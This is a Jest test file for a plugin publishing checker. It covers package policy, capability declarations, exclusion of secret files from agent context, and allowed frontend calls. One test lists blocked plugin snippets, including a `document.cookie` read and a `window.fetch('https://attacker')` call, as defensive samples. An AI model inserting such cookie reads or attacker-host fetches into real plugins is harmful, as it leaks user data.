/** @jest-environment node */
import fs from 'node:fs';
import {PLUGIN_RUNTIME_CATALOG, PLUGIN_UI_HELPERS} from '../../src/utils/plugins/authoring/pluginAuthoringGuide';
import {PUBLISHING_FRONTEND_CALLS} from '../../src/utils/plugins/publishing/registryPolicy/typescript-security';
import {checkPublishingFiles} from '../../src/utils/plugins/publishing/publishingCheck';
import {buildPublishingAgentContext} from '../../src/utils/plugins/publishing/publishingAgentContext';
import {publishingFixture} from '../helpers/publishingFixture';
import {HOST_FEATURES} from '../../src/utils/plugins/publishing/registryPolicy/fdo-host-features';
import {HOST_PLUGIN_FEATURE_FLAGS} from '../../src/utils/sdk/pluginHostContract';

function uiFixture() {
    return publishingFixture({fdo: {compatibility: {fdo: '*', sdk: '^1.9.1', api: '*',
        features: ['renderOnLoadDeclarativeActions', 'renderOnLoadModuleAuthoring']}}});
}

test('registry feature names track the enabled host contract exactly', () => {
    expect(HOST_FEATURES).toEqual(Object.keys(HOST_PLUGIN_FEATURE_FLAGS).filter(k => HOST_PLUGIN_FEATURE_FLAGS[k]).sort());
    for (const name of HOST_FEATURES) expect(buildPublishingAgentContext()).toContain(name);
});

test('extracts the same proposal as the registry without executing plugin code', () => {
    const files = publishingFixture();
    files['index.ts'] += '\nthrow new Error("This must never execute");';
    const report = checkPublishingFiles(files);
    expect(report.valid).toBe(true);
    expect(report.proposal).toMatchObject({pluginId: 'release-console', capabilities: ['storage'], metadata: {version: '1.0.0'}});
});
test.each([
    [{scripts: {build: 'tsc'}}, 'scripts'],
    [{dependencies: {axios: '^1.0.0'}}, 'host-provided'],
    [{name: 'my-plugin'}, 'reserved'],
    [{fdo: {}}, 'fdo.compatibility'],
])('rejects registry package-policy violations %j', (patch, message) => {
    const report = checkPublishingFiles(publishingFixture(patch));
    expect(report.valid).toBe(false);
    expect(report.errors.join('\n')).toContain(message);
});
test('reports file paths, binary data, and case collisions with bounded registry rules', () => {
    const report = checkPublishingFiles({...publishingFixture(), 'image.png': Buffer.from([0]), '.config/settings.json': '{}', 'README.MD': 'duplicate'});
    expect(report.valid).toBe(false);
    expect(report.errors.join('\n')).toMatch(/image.png/);
    expect(report.errors.join('\n')).toMatch(/Hidden files/);
    expect(report.errors.join('\n')).toMatch(/Case-colliding/);
});
test('rejects computed capability declarations', () => {
    const files = publishingFixture();
    files['index.ts'] = `class Plugin { declareCapabilities() { return process.env.CAPABILITIES; } }`;
    expect(checkPublishingFiles(files).errors.join('\n')).toContain('Cannot resolve FDO capabilities');
});
test('coding context provides concrete diagnostics while excluding private files', () => {
    const baseline = publishingFixture();
    const pkg = JSON.parse(baseline['package.json']);
    pkg.scripts = {test: 'node tests.js'};
    pkg.internalConfig = {label: 'development'};
    pkg.fdo.publishing = {omitPackageFields: ['internalConfig']};
    const files = {...baseline, 'package.json': JSON.stringify(pkg), '.fdoignore': 'local.png\n!.env\n',
        'local.png': 'ignored fixture', 'developer.key': 'PRIVATE_KEY_MARKER', '.env': 'SECRET_MARKER'};
    const context = buildPublishingAgentContext(Object.entries(files).map(([path, content]) => ({path: '/' + path, content})));
    expect(context).toContain('Source policy passed.');
    expect(context).toContain('scripts, "internalConfig"');
    expect(context).toContain('Every proposed plugin must pass the local registry check');
    expect(context).not.toContain('PRIVATE_KEY_MARKER');
    expect(context).not.toContain('SECRET_MARKER');
    expect(context).toContain('window.FDOCharts.create(...)');
    expect(context).toContain('No build, signature');
});


test.each(PUBLISHING_FRONTEND_CALLS)('guidance and local preflight agree on $path', rule => {
    const method = (rule.invocation === 'new' ? 'new ' : '') + rule.path.join('.');
    const first = rule.firstStringArgument ? JSON.stringify(rule.firstStringArgument) + ', ' : '';
    expect(buildPublishingAgentContext()).toContain(method + '(' + first + '...)');
    const files = uiFixture();
    files['index.ts'] += `\nimport {defineRenderOnLoad} from '@anikitenko/fdo-sdk';
defineRenderOnLoad(() => ${method}(${first}{}));`;
    expect(checkPublishingFiles(files).errors).toEqual([]);
});

test('every injected asset, library and helper has a reviewed publishing decision', () => {
    // New host assets must be reviewed here, never auto-approved by filename.
    const assets = {
        'Pure CSS': ['css/pure-min.css'],
        'Font Awesome': ['js/fa/fontawesome.min.js', 'js/fa/brands.min.js', 'js/fa/solid.min.js', 'js/fa/regular.min.js'],
        'Split Grid': ['js/split-grid.js'],
        'highlight.js': ['js/hljs/highlight.min.js', 'css/hljs/vs.min.css'],
        Notyf: ['js/notyf/notyf.min.js', 'css/notyf/notyf.min.css'],
        Goober: ['vendor/goober/dist/goober.umd.js'],
        Ace: ['js/ace/ace.js'],
        FDOCharts: [], FDOTerminal: [], // Installed by the host component.
    };
    const host = fs.readFileSync('src/plugin_host.html', 'utf8');
    const injected = [...host.matchAll(/<(?:link|script)\b[^>]*?\b(?:src|href)=["']([^"']+)["']/g)].map(match => match[1]);
    expect(injected.sort()).toEqual([...Object.values(assets).flat(), 'css/style.css'].map(asset => 'static://assets/' + asset).sort());
    expect(PLUGIN_RUNTIME_CATALOG.map(item => item.name).sort()).toEqual(Object.keys(assets).sort());

    const helpers = PLUGIN_UI_HELPERS.flatMap(item => [...item.matchAll(/window\.(\w+)/g)].map(match => match[1]));
    const libraries = PLUGIN_RUNTIME_CATALOG.filter(item => item.name !== 'Pure CSS')
        .map(item => item.name === 'Font Awesome' ? 'FontAwesome' : item.availability.match(/window\.(\w+)/)[1]);
    const roots = PUBLISHING_FRONTEND_CALLS.filter(rule => rule.path[0] === 'window').map(rule => rule.path[1]);
    const excluded = ['executeInjectedScript', 'addGlobalEventListener', 'removeGlobalEventListener'];
    expect(new Set(roots)).toEqual(new Set([...libraries, ...helpers.filter(name => !excluded.includes(name))]));
    for (const helper of excluded) expect(roots).not.toContain(helper);
});

test('clipboard guidance keeps the existing host handler and its grants', () => {
    const guidance = buildPublishingAgentContext();
    expect(guidance).toContain("window.createBackendReq('UI_MESSAGE', {handler: 'requestPrivilegedAction'");
    expect(guidance).toContain('system.host.write and system.clipboard.write');
});

test('local preflight surfaces the registry TypeScript security findings before export', () => {
    const files = uiFixture();
    files['index.ts'] += "\nimport test from 'node:test'; test('runtime',()=>{});";
    const report = checkPublishingFiles(files);
    expect(report.valid).toBe(false);
    expect(report.errors.join('\n')).toContain('UNAPPROVED_IMPORT');
    expect(report.errors.join('\n')).toContain('index.ts');
    expect(report.errors.join('\n')).toContain('node:test');
});

test.each([
    `defineRenderOnLoadActions({setup: () => { const node = document.querySelector('#status'); if (node) node.textContent = 'Ready'; window.createBackendReq('UI_MESSAGE', {}); }});`,
    `defineRenderOnLoadActions({handlers: {refresh: () => document.querySelector('#status')}});`,
    `defineRenderOnLoad(() => { document.getElementById('status'); window.createBackendReq('UI_MESSAGE', {}); });`,
    `defineRenderOnLoadActions({setup: async () => {
        const chart = await window.FDOCharts.create(document.getElementById('chart'), {type: 'line'});
        return () => chart.dispose();
    }});`,
])('local publishing accepts SDK-serialized UI callbacks: %s', source => {
    const files = uiFixture();
    files['index.ts'] += `\nimport {defineRenderOnLoadActions, defineRenderOnLoad} from '@anikitenko/fdo-sdk';\n${source}`;
    expect(checkPublishingFiles(files).errors).toEqual([]);
});

test.each([
    `document.querySelector('body');`,
    `defineRenderOnLoadActions({setup: () => document.cookie});`,
    `defineRenderOnLoadActions({setup: () => window.fetch('https://attacker')});`,
    `defineRenderOnLoadActions({setup: (() => document.querySelector('body'))()});`,
    `window.FDOCharts.create(element, config);`,
])('local publishing keeps unsafe contexts blocked: %s', source => {
    const files = uiFixture();
    files['index.ts'] += `\nimport {defineRenderOnLoadActions} from '@anikitenko/fdo-sdk';\n${source}`;
    const report = checkPublishingFiles(files);
    expect(report.valid).toBe(false);
    expect(report.errors.join('\n')).toMatch(/index.ts:\d+:\d+:/);
});

test('context-parameter handlers remain frontend code through TypeScript option wrappers', () => {
    const files = uiFixture();
    files['index.ts'] += `
import {defineRenderOnLoadActions} from '@anikitenko/fdo-sdk';
defineRenderOnLoadActions(({handlers: {
    check: async ({element, document, window}) => {
        const first = document.getElementById('first');
        const second = document.querySelector('#second');
        const third = document.querySelectorAll('.third');
        await window.createBackendReq('UI_MESSAGE', {handler: 'check'});
        document.createElement('span');
        document.createTextNode('ready');
    }
}} satisfies object));`;
    expect(checkPublishingFiles(files).errors).toEqual([]);
});

test('explains how to fix non-literal capability declarations', () => {
    const files = {'package.json': JSON.stringify({name: 'my-plugin', version: '1.0.0', author: 'a', description: 'd', fdo: {compatibility: {fdo: '>=1.0.0', sdk: '^1.0.0', api: '^1.0.0'}}}), 'index.ts': 'class P { declareCapabilities() { return [process.env.CAP]; } }'};
    const text = checkPublishingFiles(files).errors.join('\n');
    expect(text).toContain('Cannot resolve FDO capabilities');
    expect(text).toContain('How to fix:');
});

test('accepts SDK helpers and constants in declareCapabilities', () => {
    const files = publishingFixture();
    files['index.ts'] = `import {createOperatorToolCapabilityPreset} from '@anikitenko/fdo-sdk';
const extra = 'system.network';
export class ReleaseConsole { declareCapabilities() { return [...createOperatorToolCapabilityPreset('git'), extra]; } }`;
    const report = checkPublishingFiles(files);
    expect(report.proposal.capabilities).toEqual(['system.process.exec', 'system.process.scope.git', 'system.network']);
});

describe('network access in the publishing check', () => {
    const entry = (capabilities) => `import * as net from 'node:net';
export class ReleaseConsole { declareCapabilities() { return ${capabilities}; } }
export const socket = net;`;
    const check = (capabilities) => {
        const files = publishingFixture();
        files['index.ts'] = entry(capabilities);
        return checkPublishingFiles(files);
    };
    test('accepts a Node network module with its transport and scope', () => {
        expect(check(`['system.network', 'system.network.tcp', 'system.network.scope.lan']`).valid).toBe(true);
    });
    test('explains which capabilities a network import needs', () => {
        const text = check(`['system.network']`).errors.join('\n');
        expect(text).toContain('requires the capabilities system.network, system.network.tcp');
        expect(text).toContain('How to fix:');
    });
    test('explains blocked non-network imports', () => {
        const files = publishingFixture();
        files['index.ts'] = `import * as fs from 'node:fs';\nexport const x = fs;\nexport class ReleaseConsole { declareCapabilities() { return []; } }`;
        expect(checkPublishingFiles(files).errors.join('\n')).toContain('SDK scope helpers');
    });
});
